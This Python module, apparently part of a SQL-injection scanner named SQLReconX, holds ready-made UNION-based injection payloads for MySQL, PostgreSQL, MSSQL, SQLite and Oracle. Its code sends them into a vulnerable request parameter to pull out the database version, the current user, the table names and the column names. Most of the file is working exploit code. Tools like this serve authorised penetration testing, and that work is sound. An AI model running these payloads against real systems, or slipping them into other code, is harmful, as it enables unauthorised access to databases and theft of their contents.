"""
Data Extractor — SQLReconX v3
Post-detection module: enumerates DB version, name, tables, and columns
using UNION-based and error-based extraction once a vulnerability is confirmed.
"""
import re
from typing import Optional, List
from structlog import get_logger
from sqlreconx.core.models import ExtractionResult
from sqlreconx.http.request import ParsedRequest
from sqlreconx.analysis.error_fingerprint import ErrorFingerprintDB

logger = get_logger(__name__)

# Extraction queries keyed by DB type
EXTRACT_QUERIES = {
    "MySQL": {
        "version":    "' UNION SELECT version(),NULL-- -",
        "current_db": "' UNION SELECT database(),NULL-- -",
        "current_user": "' UNION SELECT user(),NULL-- -",
        "tables":     "' UNION SELECT GROUP_CONCAT(table_name SEPARATOR ','),NULL FROM information_schema.tables WHERE table_schema=database()-- -",
        "columns":    "' UNION SELECT GROUP_CONCAT(column_name SEPARATOR ','),NULL FROM information_schema.columns WHERE table_name='{table}'-- -",
    },
    "PostgreSQL": {
        "version":    "' UNION SELECT version(),NULL-- -",
        "current_db": "' UNION SELECT current_database(),NULL-- -",
        "current_user": "' UNION SELECT current_user,NULL-- -",
        "tables":     "' UNION SELECT string_agg(table_name,','),NULL FROM information_schema.tables WHERE table_schema='public'-- -",
        "columns":    "' UNION SELECT string_agg(column_name,','),NULL FROM information_schema.columns WHERE table_name='{table}'-- -",
    },
    "MSSQL": {
        "version":    "' UNION SELECT @@version,NULL-- -",
        "current_db": "' UNION SELECT DB_NAME(),NULL-- -",
        "current_user": "' UNION SELECT SYSTEM_USER,NULL-- -",
        "tables":     "' UNION SELECT STRING_AGG(name,','),NULL FROM sysobjects WHERE xtype='U'-- -",
        "columns":    "' UNION SELECT STRING_AGG(name,','),NULL FROM syscolumns WHERE id=OBJECT_ID('{table}')-- -",
    },
    "SQLite": {
        "version":    "' UNION SELECT sqlite_version(),NULL-- -",
        "current_db": "' UNION SELECT 'sqlite',NULL-- -",
        "current_user": "' UNION SELECT 'N/A',NULL-- -",
        "tables":     "' UNION SELECT GROUP_CONCAT(name,','),NULL FROM sqlite_master WHERE type='table'-- -",
        "columns":    "' UNION SELECT GROUP_CONCAT(name,','),NULL FROM pragma_table_info('{table}')-- -",
    },
    "Oracle": {
        "version":    "' UNION SELECT banner,NULL FROM v$version WHERE ROWNUM=1-- -",
        "current_db": "' UNION SELECT global_name,NULL FROM global_name-- -",
        "current_user": "' UNION SELECT user,NULL FROM dual-- -",
        "tables":     "' UNION SELECT LISTAGG(table_name,',') WITHIN GROUP (ORDER BY table_name),NULL FROM user_tables-- -",
        "columns":    "' UNION SELECT LISTAGG(column_name,',') WITHIN GROUP (ORDER BY column_name),NULL FROM user_tab_columns WHERE table_name=UPPER('{table}')-- -",
    },
}

# Simple value extractor pattern — looks for anything between SQRX markers or common delimiters
VALUE_PATTERN = re.compile(r"([a-zA-Z0-9_.\-\s,/@:+]{2,200})")


class Extractor:
    def __init__(self, client, config):
        self.client = client
        self.config = config
        self.fingerprint = ErrorFingerprintDB()

    async def extract(
        self,
        parsed: ParsedRequest,
        param: str,
        db_type: str,
        col_count: int = 0,
    ) -> ExtractionResult:
        if col_count < 1:
            logger.warning("extraction_refused_unknown_col_count",
                           param=param, db_type=db_type)
            return ExtractionResult()
        result = ExtractionResult()
        if not self.config.extraction.enabled:
            return result

        queries = EXTRACT_QUERIES.get(db_type, EXTRACT_QUERIES.get("MySQL", {}))
        if not queries:
            return result

        # Adjust NULL padding to match actual column count
        null_pad = ",".join(["NULL"] * max(col_count - 1, 0))

        async def run_query(template: str) -> Optional[str]:
            try:
                payload = template
                # Replace trailing NULL with proper padding
                payload = re.sub(r",NULL-- -$", f"{(',' + null_pad) if null_pad else ''}-- -", payload)
                resp = await self.client.request(
                    parsed.method,
                    parsed.build_url(param, payload),
                    headers=parsed.headers,
                    content=parsed.body,
                )
                # Try to pull meaningful text from the response
                matches = VALUE_PATTERN.findall(resp.text)
                if matches:
                    # Return the longest plausible value
                    return max(matches, key=len).strip()
            except Exception as e:
                logger.warning("extraction_query_failed", error=str(e))
            return None

        # DB version
        if self.config.extraction.db_enum:
            val = await run_query(queries.get("version", ""))
            if val:
                result.db_version = val
            val = await run_query(queries.get("current_db", ""))
            if val:
                result.current_db = val
            val = await run_query(queries.get("current_user", ""))
            if val:
                result.current_user = val

        # Table enumeration
        if self.config.extraction.table_enum:
            val = await run_query(queries.get("tables", ""))
            if val:
                result.tables = [t.strip() for t in val.split(",") if t.strip()]

        # Column enumeration
        if self.config.extraction.column_enum and result.tables:
            for table in result.tables[:5]:
                col_query = queries.get("columns", "").replace("{table}", table)
                val = await run_query(col_query)
                if val:
                    result.columns[table] = [c.strip() for c in val.split(",") if c.strip()]

        logger.info(
            "extraction_complete",
            db=db_type,
            version=result.db_version,
            tables=len(result.tables),
        )
        return result
